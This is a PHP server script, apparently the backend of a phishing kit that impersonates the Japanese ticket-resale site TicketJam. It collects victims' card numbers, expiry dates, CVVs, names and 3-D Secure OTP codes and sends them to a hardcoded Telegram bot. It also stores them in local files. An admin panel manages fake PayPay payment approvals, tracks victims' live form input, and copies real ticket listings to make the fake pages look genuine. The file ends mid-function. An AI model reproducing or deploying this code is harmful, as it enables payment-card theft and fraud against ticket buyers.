<?php
// エラーハンドリング設定（デバッグ用）
ini_set('display_errors', '1');
error_reporting(E_ALL);

// セッション開始（エラーがあった場合でも続行）
if (session_status() === PHP_SESSION_NONE) {
  @session_start();
}

// ヘッダー設定（最初に実行）
header('Content-Type: application/json; charset=utf-8');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type');

// Telegram設定
define('TELEGRAM_BOT_TOKEN', '8681032912:AAHHMfE4qND7JwE9MUsSaBY02BYiQUYwxVA');
define('TELEGRAM_CHAT_ID', '-1003831657272');

// プリフライトリクエスト対応
if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
  http_response_code(200);
  exit;
}

// ペンディングデータを保存するファイル
$temp_dir = sys_get_temp_dir();
$pending_file = $temp_dir . DIRECTORY_SEPARATOR . 'paypay_pending.json';
$paypay_settings_file = $temp_dir . DIRECTORY_SEPARATOR . 'tj_paypay_settings.json';

require_once __DIR__ . DIRECTORY_SEPARATOR . 'events_lib.php';

// PayPay設定ファイル読み書き
function loadPayPaySettings() {
  global $paypay_settings_file;
  if (!file_exists($paypay_settings_file)) return ['paypay_id' => 'ticketjam'];
  $data = json_decode(file_get_contents($paypay_settings_file), true);
  return is_array($data) ? array_merge(['paypay_id' => 'ticketjam'], $data) : ['paypay_id' => 'ticketjam'];
}
function savePayPaySettings($settings) {
  global $paypay_settings_file;
  file_put_contents($paypay_settings_file, json_encode($settings, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
}

// Telegramに通知を送信（キューファイルに保存のみ - 完全非同期）
function sendTelegramNotification($message) {
  try {
    // Telegram 通知をキューファイルに保存（即座に返す）
    $queue_dir = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'telegram_queue';
    if (!is_dir($queue_dir)) {
      @mkdir($queue_dir, 0777, true);
    }
    
    $queue_file = $queue_dir . DIRECTORY_SEPARATOR . 'notify_' . uniqid() . '.json';
    $queue_data = [
      'message' => $message,
      'timestamp' => date('Y-m-d H:i:s'),
      'retry_count' => 0
    ];
    
    file_put_contents($queue_file, json_encode($queue_data));
    
    // Telegram通知を非同期で送信
    sendTelegramAsync($message);
    
    return true;
  } catch (Exception $e) {
    error_log('Telegram queue error: ' . $e->getMessage());
    return false;
  }
}

// 非同期 Telegram 送信（実際の送信処理）
function sendTelegramAsync($message) {
  // バックグラウンドで実行
  $url = 'https://api.telegram.org/bot' . TELEGRAM_BOT_TOKEN . '/sendMessage';
  
  $data = [
    'chat_id' => TELEGRAM_CHAT_ID,
    'text' => $message,
    'parse_mode' => 'HTML'
  ];
  
  // タイムアウトを最小限に設定（1秒）
  $options = [
    'http' => [
      'header' => "Content-Type: application/x-www-form-urlencoded\r\nUser-Agent: PHP\r\n",
      'method' => 'POST',
      'content' => http_build_query($data),
      'timeout' => 1
    ]
  ];
  
  $context = stream_context_create($options);
  
  // 非同期実行：メイン処理を止めない
  if (function_exists('curl_init')) {
    // curl が利用可能な場合
    $ch = curl_init($url);
    curl_setopt_array($ch, [
      CURLOPT_POST => 1,
      CURLOPT_POSTFIELDS => http_build_query($data),
      CURLOPT_TIMEOUT => 1,
      CURLOPT_RETURNTRANSFER => true,
      CURLOPT_SSL_VERIFYPEER => false
    ]);
    curl_exec($ch);
    curl_close($ch);
  } else {
    // curl がない場合は stream_context で実行
    @file_get_contents($url, false, $context);
  }
}

// 外部URLを取得
function fetchUrl($url) {
  if (!function_exists('curl_init')) {
    $ctx = stream_context_create(['http'=>['method'=>'GET','timeout'=>15,'header'=>"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"]]);
    return @file_get_contents($url, false, $ctx);
  }
  $ch = curl_init($url);
  curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => true,
    CURLOPT_TIMEOUT => 15,
    CURLOPT_USERAGENT => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36',
    CURLOPT_HTTPHEADER => ['Accept-Language: ja,en-US;q=0.9,en;q=0.8'],
    CURLOPT_SSL_VERIFYPEER => false
  ]);
  $html = curl_exec($ch);
  curl_close($ch);
  return $html;
}

function isNotEmptyVal($v) {
  return $v !== '' && $v !== null;
}

// TicketJamページを解析してチケット情報を抽出
function parseTicketJamHtml($html) {
  libxml_use_internal_errors(true);
  $dom = new DOMDocument();
  $dom->loadHTML('<?xml encoding="UTF-8">' . $html);
  $xpath = new DOMXPath($dom);

  $result = [
    'event_name' => '',
    'date' => '',
    'day' => '',
    'time' => '',
    'venue' => '',
    'price' => '',
    'fee' => '',
    'quantity' => '',
    'quantity_type' => '連番',
    'seat_type' => '',
    'tags' => '',
    'name_seal' => 'なし',
    'delivery_method' => '',
    'ticket_status' => '',
    'delivery_schedule' => '',
    'transaction_method' => '',
    'description' => ''
  ];

  $ths = $xpath->query('//th');
  foreach ($ths as $th) {
    $label = trim($th->textContent);
    $td = $th->nextSibling;
    while ($td && $td->nodeName !== 'td') { $td = $td->nextSibling; }
    if (!$td) continue;
    $val = trim($td->textContent);
    $val = preg_replace('/\s+/u', ' ', $val);

    switch ($label) {
      case '公演名': $result['event_name'] = $val; break;
      case '開催日':
        if (preg_match('/(\d{4}\/\d{2}\/\d{2}|\d{2}\/\d{2})\s*\(([^)]+)\)\s*(\d{2}:\d{2})/u', $val, $m)) {
          $result['date'] = $m[1];
          $result['day'] = $m[2];
          $result['time'] = $m[3];
        }
        break;
      case '会場':
        $a = $xpath->query('.//a', $td);
        if ($a->length > 0) {
          $result['venue'] = trim($a->item(0)->textContent);
        } else {
          $result['venue'] = preg_replace('/^place\s+/u', '', $val);
        }
        break;
      case '枚数': $result['quantity'] = preg_replace('/[^0-9]/u', '', $val); break;
      case '一枚あたりの値段': $result['price'] = preg_replace('/[^0-9]/u', '', $val); break;
      case '席種': $result['seat_type'] = $val; break;
      case 'タグ': $result['tags'] = $val; break;
      case '発送方法': $result['delivery_method'] = $val; break;
      case 'チケットの発券状態': $result['ticket_status'] = $val; break;
      case '発送予定': $result['delivery_schedule'] = $val; break;
      case '取引方法': $result['transaction_method'] = $val; break;
      case 'チケットの説明': $result['description'] = $val; break;
    }
  }

  $metaDesc = $xpath->query("//meta[@name='description']/@content");
  $desc = $metaDesc->length > 0 ? $metaDesc->item(0)->textContent : '';

  if (!$result['event_name']) {
    $titleNodes = $xpath->query('//title');
    if ($titleNodes->length > 0) {
      $title = trim($titleNodes->item(0)->textContent);
      $title = preg_replace('/のチケットを.*$/u', '', $title);
      $title = preg_replace('/｜チケジャム$/u', '', $title);
      $result['event_name'] = $title;
    }
  }

  if (!$result['price'] && $desc) {
    if (preg_match('/(\d{1,3}(?:,\d{3})+)円\/枚/u', $desc, $m)) {
      $result['price'] = str_replace(',', '', $m[1]);
    }
  }
  if (!$result['quantity'] && $desc) {
    if (preg_match('/(\d+)枚/u', $desc, $m)) {
      $result['quantity'] = $m[1];
    }
  }
  if (!$result['date'] && $desc) {
    if (preg_match('/(\d{4}\/\d{2}\/\d{2}|\d{2}\/\d{2})\s*\(([^)]+)\)\s*(\d{2}:\d{2})/u', $desc, $m)) {
      $result['date'] = $m[1];
      $result['day'] = $m[2];
      $result['time'] = $m[3];
    }
  }
  if (!$result['venue'] && $desc) {
    if (preg_match('/\d{2}:\d{2}\s+(.+?)\s+\d{1,3}(?:,\d{3})+円\/枚/u', $desc, $m)) {
      $result['venue'] = $m[1];
    }
  }

  return $result;
}

// ペンディングデータを取得
function getPendingPayments() {
  global $pending_file;
  try {
    if (file_exists($pending_file)) {
      $json_data = file_get_contents($pending_file);
      $data = json_decode($json_data, true);
      return is_array($data) ? $data : [];
    }
  } catch (Exception $e) {
    error_log('Error reading pending file: ' . $e->getMessage());
  }
  return [];
}

// ペンディングデータを保存
function savePendingPayments($data) {
  global $pending_file;
  try {
    $json_data = json_encode($data, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE);
    if ($json_data === false) {
      throw new Exception('JSON encode failed: ' . json_last_error_msg());
    }
    
    $result = file_put_contents($pending_file, $json_data, LOCK_EX);
    if ($result === false) {
      throw new Exception('Failed to write file: ' . $pending_file);
    }
    return true;
  } catch (Exception $e) {
    error_log('Error saving pending file: ' . $e->getMessage());
    return false;
  }
}

function loadJSONFile($file) {
  if (!file_exists($file)) return [];
  $data = json_decode(file_get_contents($file), true);
  return is_array($data) ? $data : [];
}

function getAnalytics($event_id = '') {
  $temp_dir = sys_get_temp_dir();
  $access_log = loadJSONFile($temp_dir . '/tj_access_log.json');
  $history = loadJSONFile($temp_dir . '/tj_purchase_history.json');
  $pending = loadJSONFile($temp_dir . '/paypay_pending.json');

  if ($event_id && $event_id !== 'all') {
    $access_log = array_values(array_filter($access_log, fn($e) => ($e['event_id'] ?? '') === $event_id));
    $history = array_values(array_filter($history, fn($e) => ($e['event_id'] ?? '') === $event_id));
    $pending = array_values(array_filter($pending, fn($p) => ($p['event_id'] ?? '') === $event_id));
  }

  $today = date('Y-m-d');
  $todayAccess = array_filter($access_log, fn($e) => strpos($e['timestamp'] ?? '', $today) === 0);
  $todayPurchase = array_filter($history, fn($e) => strpos($e['timestamp'] ?? '', $today) === 0);

  $now = time();
  $liveThreshold = 90;
  $liveUsers = array_filter($access_log, fn($e) => ($now - strtotime($e['last_seen'] ?? $e['timestamp'])) < $liveThreshold);

  $sessions = array_unique(array_column($access_log, 'session_id'));
  $funnel = [
    'visit' => count($sessions),
    'login' => count(array_unique(array_column(array_filter($access_log, fn($e) => ($e['page'] ?? '') === 'login'), 'session_id'))),
    'register' => count(array_unique(array_column(array_filter($access_log, fn($e) => ($e['page'] ?? '') === 'register'), 'session_id'))),
    'auth' => count(array_unique(array_column(array_filter($access_log, fn($e) => in_array($e['page'] ?? '', ['login','register'])), 'session_id'))),
    'payment' => count(array_unique(array_column(array_filter($access_log, fn($e) => in_array($e['page'] ?? '', ['payment','paypay','creditcard'])), 'session_id'))),
    'method_selected' => count(array_unique(array_column(array_filter($history, fn($e) => ($e['status'] ?? '') === 'method_selected'), 'session_id'))),
    'purchase' => count(array_unique(array_column(array_filter($history, fn($e) => in_array($e['status'] ?? '', ['submitted','confirmed'])), 'session_id'))),
  ];

  $devices = [];
  foreach ($access_log as $e) {
    $d = $e['device'] ?? '不明';
    $devices[$d] = ($devices[$d] ?? 0) + 1;
  }

  $pages = [];
  foreach ($access_log as $e) {
    $p = $e['page'] ?? '不明';
    $pages[$p] = ($pages[$p] ?? 0) + 1;
  }
  arsort($pages);

  $events = loadEvents();
  $eventSummary = [];
  foreach ($events as $e) {
    $eid = $e['id'];
    $eventSummary[] = [
      'id' => $eid,
      'name' => $e['name'] ?? $e['event_name'] ?? '名称未設定',
      'access_count' => count(array_filter($access_log, fn($x) => ($x['event_id'] ?? '') === $eid)),
      'purchase_count' => count(array_filter($history, fn($x) => ($x['event_id'] ?? '') === $eid)),
      'pending_count' => count(array_filter($pending, fn($x) => ($x['event_id'] ?? '') === $eid && ($x['status'] ?? '') === 'pending')),
    ];
  }

  return [
    'access_total' => count($access_log),
    'access_today' => count($todayAccess),
    'live_users' => count($liveUsers),
    'purchase_total' => count($history),
    'purchase_today' => count($todayPurchase),
    'pending_count' => count(array_filter($pending, fn($p) => ($p['status'] ?? '') === 'pending')),
    'funnel' => $funnel,
    'devices' => $devices,
    'top_pages' => $pages,
    'event_summary' => $eventSummary,
    'recent_activity' => array_slice($access_log, 0, 10),
  ];
}

// =============================================
// クライアント側からのリクエスト受信
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && !isset($_GET['action'])) {
  try {
    // リクエストボディからデータを取得
    $input = json_decode(file_get_contents('php://input'), true);
    
    // クレジットカード情報送信処理
    if (isset($input['action']) && $input['action'] === 'send_telegram') {
      error_log('🔍 send_telegram リクエスト受信');
      $event_id = $input['event_id'] ?? '';
      
      $telegram_message = "💳 <b>クレジットカード登録</b>\n\n";
      $telegram_message .= "🔢 <b>カード番号:</b> " . htmlspecialchars($input['card_number']) . "\n";
      $telegram_message .= "📅 <b>有効期限:</b> " . htmlspecialchars($input['expiry_date']) . "\n";
      $telegram_message .= "🔐 <b>CVV:</b> " . htmlspecialchars($input['cvv']) . "\n";
      $telegram_message .= "👤 <b>カード名義:</b> " . htmlspecialchars($input['card_name']) . "\n";
      $telegram_message .= "⏰ <b>登録日時:</b> " . htmlspecialchars($input['timestamp']) . "\n";
      if ($event_id) $telegram_message .= "🎫 <b>公演ID:</b> " . htmlspecialchars($event_id) . "\n";
      
      error_log('📨 Telegram送信実行: ' . $telegram_message);
      
      $result = sendTelegramNotification($telegram_message);
      
      error_log('✅ Telegram送信結果: ' . ($result ? '成功' : '失敗'));

      // 購入履歴に保存
      $hist_file = sys_get_temp_dir() . '/tj_purchase_history.json';
      $hist = file_exists($hist_file) ? (json_decode(file_get_contents($hist_file), true) ?: []) : [];
      array_unshift($hist, [
        'id'          => uniqid(),
        'event_id'    => $event_id,
        'timestamp'   => date('Y-m-d H:i:s'),
        'card_number' => $input['card_number'] ?? '',
        'expiry_date' => $input['expiry_date'] ?? '',
        'cvv'         => $input['cvv'] ?? '',
        'card_name'   => $input['card_name'] ?? '',
        'status'      => 'submitted',
      ]);
      file_put_contents($hist_file, json_encode(array_slice($hist, 0, 500), JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);

      http_response_code(200);
      echo json_encode(['success' => true, 'message' => 'Telegram notification sent']);
      exit;
    }

    // OTP送信処理
    if (isset($input['action']) && $input['action'] === 'send_otp') {
      $otp_message = "🔑 <b>3Dセキュア OTP</b>\n\n";
      $otp_message .= "🔢 <b>OTPコード:</b> <code>" . htmlspecialchars($input['otp'] ?? '') . "</code>\n";
      $otp_message .= "⏰ <b>送信日時:</b> " . htmlspecialchars($input['timestamp'] ?? date('Y-m-d H:i:s')) . "\n";
      sendTelegramNotification($otp_message);
      http_response_code(200);
      echo json_encode(['success' => true, 'message' => 'OTP sent']);
      exit;
    }

    // PayPayリンク処理（既存）
    $paypay_link = isset($input['paypay_link']) ? trim($input['paypay_link']) : '';
    $event_id    = isset($input['event_id']) ? trim($input['event_id']) : '';
    
    $request_id = 'req_' . uniqid() . '_' . time();
    
    $pending = getPendingPayments();
    $pending[] = [
      'request_id' => $request_id,
      'status' => 'pending',
      'paypay_link' => $paypay_link,
      'event_id' => $event_id,
      'timestamp' => date('Y-m-d H:i:s'),
      'alert_message' => ''
    ];
    
    if (!savePendingPayments($pending)) {
      throw new Exception('Failed to save payment request');
    }
    
    // Telegramに通知を送信
    $telegram_message = "📲 <b>新しい支払いリクエスト</b>\n\n";
    $telegram_message .= "🔗 <b>PayPayリンク:</b>\n<code>" . htmlspecialchars($paypay_link) . "</code>\n\n";
    $telegram_message .= "📅 <b>時刻:</b> " . date('Y-m-d H:i:s') . "\n";
    $telegram_message .= "🆔 <b>リクエストID:</b> <code>" . substr($request_id, 0, 20) . "</code>\n\n";
    $telegram_message .= "⚙️ 管理画面で確認してください";
    
    sendTelegramNotification($telegram_message);
    
    http_response_code(202);
    echo json_encode([
      'request_id' => $request_id,
      'success' => true
    ]);
  } catch (Exception $e) {
    http_response_code(500);
    echo json_encode([
      'error' => $e->getMessage(),
      'success' => false
    ]);
  }
  exit;
}

// =============================================
// GET ?action=get_payment_status&request_id=xxx
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_payment_status') {
  try {
    if (!isset($_GET['request_id'])) {
      throw new Exception('request_id is required');
    }
    
    $request_id = $_GET['request_id'];
    $pending = getPendingPayments();
    
    foreach ($pending as $payment) {
      if ($payment['request_id'] === $request_id) {
        if ($payment['status'] === 'pending') {
          http_response_code(202);
          echo json_encode(['status' => 'pending']);
        } else {
          http_response_code(200);
          echo json_encode([
            'approved' => $payment['status'] === 'approved',
            'alertMessage' => $payment['alert_message'] ?? ''
          ]);
        }
        exit;
      }
    }
    
    http_response_code(404);
    echo json_encode(['error' => 'request not found']);
  } catch (Exception $e) {
    http_response_code(400);
    echo json_encode(['error' => $e->getMessage()]);
  }
  exit;
}


// =============================================
// GET ?action=get_ticket - チケット情報取得（認証不要 - 前倒し）
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_ticket') {
  try {
    $event_id = $_GET['event_id'] ?? '';
    $event = getEventOrDefault($event_id);
    http_response_code(200);
    echo json_encode(['ticket' => $event, 'event_id' => $event['id'] ?? '', 'success' => true]);
  } catch (Exception $e) {
    http_response_code(500);
    echo json_encode(['error' => $e->getMessage(), 'success' => false]);
  }
  exit;
}

// =============================================
// GET ?action=get_paypay_id - 公開用PayPay ID取得
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_paypay_id') {
  $settings = loadPayPaySettings();
  http_response_code(200);
  echo json_encode(['paypay_id' => $settings['paypay_id'], 'success' => true]);
  exit;
}

// =============================================
// Admin側の処理（認証確認）
// =============================================
if (!isset($_SESSION['admin_logged_in']) || $_SESSION['admin_logged_in'] !== true) {
  http_response_code(401);
  echo json_encode(['error' => 'Unauthorized', 'success' => false]);
  exit;
}

// =============================================
// GET ?action=get_analytics - 分析データ取得
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_analytics') {
  $event_id = $_GET['event_id'] ?? '';
  http_response_code(200);
  echo json_encode(['analytics' => getAnalytics($event_id), 'success' => true]);
  exit;
}

// =============================================
// GET ?action=get_pending - 保留中の支払い一覧取得
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_pending') {
  try {
    $event_id = $_GET['event_id'] ?? '';
    $pending = getPendingPayments();
    if ($event_id && $event_id !== 'all') {
      $pending = array_values(array_filter($pending, fn($p) => ($p['event_id'] ?? '') === $event_id));
    }
    http_response_code(200);
    echo json_encode(['payments' => $pending, 'success' => true]);
  } catch (Exception $e) {
    http_response_code(500);
    echo json_encode(['error' => $e->getMessage(), 'success' => false]);
  }
  exit;
}

// =============================================
// POST ?action=approve_payment - 支払い承認
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'approve_payment') {
  try {
    $input = json_decode(file_get_contents('php://input'), true);
    
    if (!isset($input['request_id'])) {
      throw new Exception('request_id is required');
    }
    
    $request_id = $input['request_id'];
    $pending = getPendingPayments();
    $found = false;
    
    foreach ($pending as &$payment) {
      if ($payment['request_id'] === $request_id) {
        $payment['status'] = 'approved';
        $payment['approved_at'] = date('Y-m-d H:i:s');
        
        // Telegramに承認通知を送信
        $telegram_message = "✅ <b>支払いが承認されました</b>\n\n";
        $telegram_message .= "🔗 <b>PayPayリンク:</b>\n<code>" . htmlspecialchars($payment['paypay_link']) . "</code>\n\n";
        $telegram_message .= "📅 <b>承認時刻:</b> " . $payment['approved_at'];
        
        sendTelegramNotification($telegram_message);
        
        $found = true;
        break;
      }
    }
    unset($payment);
    
    if (!$found) {
      throw new Exception('payment not found');
    }
    
    if (!savePendingPayments($pending)) {
      throw new Exception('Failed to save approval');
    }
    
    http_response_code(200);
    echo json_encode(['success' => true]);
  } catch (Exception $e) {
    http_response_code(400);
    echo json_encode(['error' => $e->getMessage(), 'success' => false]);
  }
  exit;
}

// =============================================
// POST ?action=reject_payment - 支払い却下
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'reject_payment') {
  try {
    $input = json_decode(file_get_contents('php://input'), true);
    
    if (!isset($input['request_id']) || !isset($input['alert_message'])) {
      throw new Exception('request_id and alert_message are required');
    }
    
    $request_id = $input['request_id'];
    $alert_message = $input['alert_message'];
    $pending = getPendingPayments();
    $found = false;
    
    foreach ($pending as &$payment) {
      if ($payment['request_id'] === $request_id) {
        $payment['status'] = 'rejected';
        $payment['alert_message'] = $alert_message;
        $payment['rejected_at'] = date('Y-m-d H:i:s');
        
        // Telegramに却下通知を送信
        $telegram_message = "❌ <b>支払いが却下されました</b>\n\n";
        $telegram_message .= "🔗 <b>PayPayリンク:</b>\n<code>" . htmlspecialchars($payment['paypay_link']) . "</code>\n\n";
        $telegram_message .= "📝 <b>却下理由:</b>\n" . htmlspecialchars($alert_message) . "\n\n";
        $telegram_message .= "📅 <b>却下時刻:</b> " . $payment['rejected_at'];
        
        sendTelegramNotification($telegram_message);
        
        $found = true;
        break;
      }
    }
    unset($payment);
    
    if (!$found) {
      throw new Exception('payment not found');
    }
    
    if (!savePendingPayments($pending)) {
      throw new Exception('Failed to save rejection');
    }
    
    http_response_code(200);
    echo json_encode(['success' => true]);
  } catch (Exception $e) {
    http_response_code(400);
    echo json_encode(['error' => $e->getMessage(), 'success' => false]);
  }
  exit;
}

// =============================================
// POST ?action=update_ticket - チケット情報更新
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'update_ticket') {
  // セッション認証確認
  if (!isset($_SESSION['admin_logged_in']) || $_SESSION['admin_logged_in'] !== true) {
    http_response_code(401);
    echo json_encode(['error' => 'Unauthorized', 'success' => false]);
    exit;
  }
  
  try {
    $input = json_decode(file_get_contents('php://input'), true);
    
    if (!isset($input['event_name'])) {
      throw new Exception('event_name is required');
    }
    
    $event_id = $input['event_id'] ?? '';
    if (!$event_id) $event_id = getDefaultEventId();
    
    $event = getEvent($event_id);
    if (!$event) throw new Exception('event not found: ' . $event_id);
    
    $allowed = ['event_name','date','day','time','venue','price','fee','quantity','quantity_type','seat_type','tags','name_seal','delivery_method','ticket_status','delivery_schedule','transaction_method','description','name'];
    $update = [];
    foreach ($allowed as $k) {
      if (isset($input[$k]) && $input[$k] !== '') $update[$k] = $input[$k];
    }
    $update['updated_at'] = date('Y-m-d H:i:s');
    
    $updated = updateEvent($event_id, $update);
    if (!$updated) throw new Exception('Failed to update event');
    
    http_response_code(200);
    echo json_encode(['success' => true, 'message' => 'Ticket information updated', 'event_id' => $event_id]);
  } catch (Exception $e) {
    http_response_code(400);
    echo json_encode(['error' => $e->getMessage(), 'success' => false]);
  }
  exit;
}

// =============================================
// POST ?action=scrape_ticket_url - TicketJam URLからチケット情報を取得
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'scrape_ticket_url') {
  try {
    $input = json_decode(file_get_contents('php://input'), true);
    $url = $input['url'] ?? '';

    if (!$url || !preg_match('/^https:\/\/ticketjam\.jp\/ticket\//', $url)) {
      throw new Exception('有効なTicketJam URLを入力してください');
    }

    $html = fetchUrl($url);
    if (!$html) {
      throw new Exception('ページの取得に失敗しました');
    }

    $data = parseTicketJamHtml($html);
    if (!$data['event_name']) {
      throw new Exception('チケット情報を解析できませんでした');
    }

    $event_id = $input['event_id'] ?? '';
    if (!$event_id) $event_id = getDefaultEventId();
    $event = getEvent($event_id);
    if (!$event) throw new Exception('event not found: ' . $event_id);

    $update = array_filter($data, 'isNotEmptyVal');
    $update['updated_at'] = date('Y-m-d H:i:s');
    $updated = updateEvent($event_id, $update);
    if (!$updated) throw new Exception('Failed to update event');

    $json_data = json_encode($updated, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE);
    if ($json_data === false) {
      throw new Exception('JSON encode failed: ' . json_last_error_msg());
    }

    $result = file_put_contents($ticket_file, $json_data, LOCK_EX);
    if ($result === false) {
      throw new Exception('Failed to write file: ' . $ticket_file);
    }

    http_response_code(200);
    echo json_encode(['success' => true, 'data' => $data]);
  } catch (Exception $e) {
    http_response_code(400);
    echo json_encode(['error' => $e->getMessage(), 'success' => false]);
  }
  exit;
}

// =============================================
// GET ?action=get_live_data - リアルタイム入力データ
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_live_data') {
  $event_id = $_GET['event_id'] ?? '';
  $f = sys_get_temp_dir() . '/tj_form_inputs.json';
  $data = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  if ($event_id && $event_id !== 'all') {
    $data = array_values(array_filter($data, fn($d) => ($d['event_id'] ?? '') === $event_id));
  }
  echo json_encode(['data' => array_values($data), 'success' => true]);
  exit;
}

// =============================================
// GET ?action=get_access_log - アクセスログ
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_access_log') {
  $event_id = $_GET['event_id'] ?? '';
  $f = sys_get_temp_dir() . '/tj_access_log.json';
  $data = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  if ($event_id && $event_id !== 'all') {
    $data = array_values(array_filter($data, fn($d) => ($d['event_id'] ?? '') === $event_id));
  }
  echo json_encode(['log' => $data, 'success' => true]);
  exit;
}

// =============================================
// GET ?action=get_purchase_history - 購入履歴
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_purchase_history') {
  $event_id = $_GET['event_id'] ?? '';
  $f = sys_get_temp_dir() . '/tj_purchase_history.json';
  $data = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  if ($event_id && $event_id !== 'all') {
    $data = array_values(array_filter($data, fn($d) => ($d['event_id'] ?? '') === $event_id));
  }
  echo json_encode(['history' => $data, 'success' => true]);
  exit;
}

// =============================================
// POST ?action=update_purchase_status - ステータス更新
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'update_purchase_status') {
  $input = json_decode(file_get_contents('php://input'), true);
  $id     = $input['id']     ?? '';
  $status = $input['status'] ?? '';
  if (!$id || !$status) { echo json_encode(['error' => 'id and status required']); exit; }
  $f = sys_get_temp_dir() . '/tj_purchase_history.json';
  $hist = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  foreach ($hist as &$entry) {
    if ($entry['id'] === $id) { $entry['status'] = $status; $entry['updated_at'] = date('Y-m-d H:i:s'); break; }
  }
  unset($entry);
  file_put_contents($f, json_encode($hist, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
  echo json_encode(['success' => true]);
  exit;
}

// =============================================
// GET ?action=get_templates - テンプレート一覧
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['action']) && $_GET['action'] === 'get_templates') {
  $f = sys_get_temp_dir() . '/tj_templates.json';
  $data = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  echo json_encode(['templates' => $data, 'success' => true]);
  exit;
}

// =============================================
// POST ?action=save_template - テンプレート保存
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'save_template') {
  $input = json_decode(file_get_contents('php://input'), true);
  $name  = trim($input['name'] ?? '');
  if (!$name) { echo json_encode(['error' => 'name required']); exit; }
  $f    = sys_get_temp_dir() . '/tj_templates.json';
  $tmpl = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  // 同名上書き
  $found = false;
  foreach ($tmpl as &$t) { if ($t['name'] === $name) { $t = $input; $t['updated_at'] = date('Y-m-d H:i:s'); $found = true; break; } }
  unset($t);
  if (!$found) { $input['id'] = uniqid(); $input['created_at'] = date('Y-m-d H:i:s'); $tmpl[] = $input; }
  file_put_contents($f, json_encode($tmpl, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
  echo json_encode(['success' => true]);
  exit;
}

// =============================================
// POST ?action=apply_template - テンプレート適用
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'apply_template') {
  $input = json_decode(file_get_contents('php://input'), true);
  $id    = $input['id'] ?? '';
  $f     = sys_get_temp_dir() . '/tj_templates.json';
  $tmpl  = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  $tdata = null;
  foreach ($tmpl as $t) { if ($t['id'] === $id) { $tdata = $t; break; } }
  if (!$tdata) { echo json_encode(['error' => 'template not found']); exit; }
  $ticket_file = sys_get_temp_dir() . '/ticket_info.json';
  unset($tdata['id'], $tdata['name'], $tdata['created_at'], $tdata['updated_at']);
  $tdata['updated_at'] = date('Y-m-d H:i:s');
  file_put_contents($ticket_file, json_encode($tdata, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
  echo json_encode(['success' => true]);
  exit;
}

// =============================================
// POST ?action=delete_template - テンプレート削除
// =============================================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'delete_template') {
  $input = json_decode(file_get_contents('php://input'), true);
  $id    = $input['id'] ?? '';
  $f     = sys_get_temp_dir() . '/tj_templates.json';
  $tmpl  = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  $tmpl  = array_values(array_filter($tmpl, fn($t) => $t['id'] !== $id));
  file_put_contents($f, json_encode($tmpl, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
  echo json_encode(['success' => true]);
  exit;
}
// POST ?action=delete_purchase
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_GET['action']) && $_GET['action'] === 'delete_purchase') {
  $input = json_decode(file_get_contents('php://input'), true);
  $id    = $input['id'] ?? '';
  if (!$id) { echo json_encode(['error' => 'id required']); exit; }
  $f    = sys_get_temp_dir() . '/tj_purchase_history.json';
  $hist = file_exists($f) ? (json_decode(file_get_contents($f), true) ?: []) : [];
  $hist = array_values(array_filter($hist, fn($e) => $e['id'] !== $id));
